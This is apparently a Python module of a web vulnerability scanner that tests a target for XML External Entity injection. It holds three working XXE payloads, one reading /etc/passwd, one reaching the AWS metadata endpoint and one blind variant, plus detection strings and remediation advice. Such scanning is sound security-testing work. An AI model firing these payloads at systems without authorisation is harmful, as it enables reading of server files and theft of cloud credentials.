from core.requestor import Requestor
from core.utils import logger


class XXEScanner:
    """
    XML External Entity (XXE) Injection Scanner.
    Tests if the server processes user-supplied XML with external entity resolution.
    """
    def __init__(self, url):
        self.url = url
        self.requestor = Requestor()
        self.vulnerabilities = []
        self.technologies = []

    def set_technologies(self, technologies):
        self.technologies = technologies

    def run(self):
        logger.info(f"[*] Testing for XXE Injection on {self.url}")

        payloads = [
            # Classic file read
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            # SSRF via XXE — AWS metadata
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root><data>&xxe;</data></root>',
            # Blind XXE with parameter entity
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><root/>',
        ]

        indicators = ["root:x:", "nobody:", "daemon:", "bin/bash", "169.254.169.254", "ami-id"]
        headers = {"Content-Type": "application/xml"}

        for payload in payloads:
            try:
                response = self.requestor.post(self.url, data=payload, headers=headers)
                if response and any(ind in response.text for ind in indicators):
                    evidence = response.text[:500]
                    finding = {
                        "type": "XML External Entity (XXE) Injection",
                        "url": self.url,
                        "severity": "Critical",
                        "risk_name": "XXE File Read / SSRF",
                        "impact": (
                            "Attacker can read internal server files (/etc/passwd, config files), "
                            "perform SSRF to steal cloud credentials (AWS/GCP metadata), "
                            "or execute denial-of-service via Billion Laughs attack."
                        ),
                        "evidence": evidence,
                        "confidence": "High",
                        "solution": [
                            "Disable external entity processing in ALL XML parsers.",
                            "Use a safe XML parser configuration (e.g., lxml with resolve_entities=False).",
                            "Prefer JSON over XML for API communication.",
                            "Validate and whitelist all XML input on the server side.",
                            "Apply server-side web application firewall (WAF) rules for XXE patterns.",
                        ]
                    }
                    self.vulnerabilities.append(finding)
                    logger.log_risk(
                        vuln_type="XML External Entity (XXE)",
                        target=self.url,
                        risk_level="Critical",
                        impact=finding["impact"],
                        evidence=evidence,
                        confidence="High",
                        solution=finding["solution"]
                    )
                    break
            except Exception as e:
                logger.error(f"XXE scanner error: {e}")

        return self.vulnerabilities
